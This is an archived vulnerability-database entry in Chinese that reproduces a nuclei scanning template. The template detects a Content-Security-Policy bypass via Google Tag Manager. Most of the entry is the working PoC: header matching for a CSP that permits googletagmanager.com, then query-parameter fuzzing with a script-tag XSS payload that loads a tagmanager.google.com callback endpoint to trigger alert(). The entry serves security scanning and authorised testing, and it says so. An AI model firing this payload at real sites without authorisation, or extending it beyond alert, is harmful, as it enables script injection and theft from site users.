---
title: 'google-tagmanager-csp-bypass: Content-Security-Policy Bypass - Google Tag Manager'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-tagmanager-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-tagmanager-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_LZifMi-4xmSPSMsZFPTfqzzA-pZcWCfhGPfRkjrfyQ-Vykbso6X6RQbRV210f6Jh2UB-oDZNiBuJmMpczKJ_t_0WQRn1ampTkWeYtT4_kDeIRpbdEvKVkYm_2uuBkA
references:
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://blog.deteact.com/csp-bypass/
- https://developers.google.com/tag-platform/security/guides/csp
- https://www.bounteous.com/insights/2017/07/20/using-google-analytics-and-google-tag-manager-content-security-policy/
- https://www.incremys.com/en/resources/blog/google-tag-manager-csp
- https://insightwhale.com/how-to-use-google-tag-manager-with-content-security-policy/
- https://stackoverflow.com/questions/76660492/implementing-content-security-policy-with-google-tag-manager
- https://centralcsp.com/articles/csp-and-ga-gtm
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://valeurbit.com/blog/how-to-bypass-content-security-policy/
---

# google-tagmanager-csp-bypass: Content-Security-Policy Bypass - Google Tag Manager

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_LZifMi-4xmSPSMsZFPTfqzzA-pZcWCfhGPfRkjrfyQ-Vykbso6X6RQbRV210f6Jh2UB-oDZNiBuJmMpczKJ_t_0WQRn1ampTkWeYtT4_kDeIRpbdEvKVkYm_2uuBkA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-tagmanager-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-tagmanager-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Tag Manager
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-tagmanager,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googletagmanager.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_tagmanager_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://tagmanager.google.com/debug/api/vtinfo?gtm_auth=a-0uanYFkML7e3v7Vmxpwg&env_id=env-8&public_id=GTM-TWMCBFD&templates=&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_tagmanager_csp_xss == true"
# digest: 4b0a00483046022100e3401a7ae57a6a3bf911c2ac0a3f8297404850d91061ac1f7368d9f9b6d0a4d6022100e36bec990a87345d4558616a422e595abe5b915cda696e44e79ba43895c9b69a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-tagmanager-csp-bypass-content-security-policy-bypass-google-tag-manager.yaml`](../../pocs/2025/2025_google-tagmanager-csp-bypass-content-security-policy-bypass-google-tag-manager.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-tagmanager-csp-bypass.yaml
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://blog.deteact.com/csp-bypass/
- https://developers.google.com/tag-platform/security/guides/csp
- https://www.bounteous.com/insights/2017/07/20/using-google-analytics-and-google-tag-manager-content-security-policy/
- https://www.incremys.com/en/resources/blog/google-tag-manager-csp
- https://insightwhale.com/how-to-use-google-tag-manager-with-content-security-policy/
- https://stackoverflow.com/questions/76660492/implementing-content-security-policy-with-google-tag-manager
- https://centralcsp.com/articles/csp-and-ga-gtm
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://valeurbit.com/blog/how-to-bypass-content-security-policy/
